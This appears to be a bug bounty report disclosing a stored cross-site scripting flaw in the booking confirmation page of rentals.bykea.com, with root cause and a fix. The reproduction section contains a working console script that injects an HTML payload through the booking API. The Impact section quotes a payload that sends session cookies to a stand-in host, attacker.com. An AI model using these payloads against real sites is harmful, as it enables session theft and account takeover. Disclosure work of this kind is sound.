# Stored XSS via Booking Name on rentals.bykea.com

## Summary

The booking confirmation page at `rentals.bykea.com/confirmation.html` renders booking data using `innerHTML` without sanitization. An attacker can submit a booking with a malicious payload in the `name` field, and when any user or admin views the confirmation page, arbitrary JavaScript executes in their browser.

## Severity

**Medium** (Stored XSS)

## Affected Asset

`https://rentals.bykea.com`

---

## Steps to Reproduce

1. Go to `https://rentals.bykea.com`
2. Open browser DevTools (F12) → Console
3. Run the following to submit a booking with XSS payload in the name field:

```javascript
fetch(`${window.APP_CONFIG.API_BASE_URL}/booking/request`, {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-Captcha-Token': await new Promise(r => 
      grecaptcha.ready(() => 
        grecaptcha.execute(window.APP_CONFIG.CAPTCHA_SITE_KEY, {action: 'booking_create'}).then(r)
      )
    )
  },
  body: JSON.stringify({
    name: "<img src=x onerror=alert('XSS-'+document.domain)>",
    phoneNumber: "03012345678",
    pickupCity: "Karachi",
    bookingDate: "2026-12-21",
    bookingTime: "06:00:00",
    bookingType: "Just Drop",
    vehicle: "Prado"
  })
}).then(r => r.json()).then(d => {
  console.log('Booking ID:', d.data.id);
  alert('Now visit: confirmation.html?id=' + d.data.id);
});
```

4. Copy the returned booking ID (e.g. `f4ed060f-9064-4de6-a8a5-200da20e0ff6`)
5. Visit `https://rentals.bykea.com/confirmation.html?id=f4ed060f-9064-4de6-a8a5-200da20e0ff6`
6. The alert box fires showing `XSS-rentals.bykea.com`

## Root Cause

In `confirmation.html`, the booking API response is rendered using `innerHTML` with unsanitized template literals:

```javascript
const booking = result.data;

const detailsHTML = `
    <div class="detail-row">
        <span class="detail-label">Name</span>
        <span class="detail-value">${booking.name || '-'}</span>
    </div>
    <div class="detail-row">
        <span class="detail-label">Mobile</span>
        <span class="detail-value">${booking.mobile || '-'}</span>
    </div>
    ...
`;

document.getElementById('bookingDetails').innerHTML = detailsHTML;
```

The `booking.name` value is inserted directly into HTML without escaping. All 6 rendered fields are injectable: `name`, `mobile`, `city`, `date`, `duration`, `vehicle`.

## Impact

- **Cookie theft** — attacker changes payload to `<img src=x onerror="fetch('https://attacker.com/steal?c='+document.cookie)">` to exfiltrate session cookies
- **Account takeover** — if admin/support staff view booking details through the same rendering, their session is compromised
- **Phishing** — inject fake login forms or redirect to attacker-controlled pages
- The XSS is **stored** — it persists on the server and fires every time the confirmation page is loaded with that booking ID

## Proof of Concept

See attached screenshot showing the alert box firing on `rentals.bykea.com` with Booking ID `f4ed060f-9064-4de6-a8a5-200da20e0ff6`.

## Recommended Fix

Replace `innerHTML` with safe DOM APIs:

```javascript
const nameEl = document.createElement('span');
nameEl.className = 'detail-value';
nameEl.textContent = booking.name || '-';
```

Or sanitize input server-side by rejecting/escaping HTML characters in booking fields before storing.
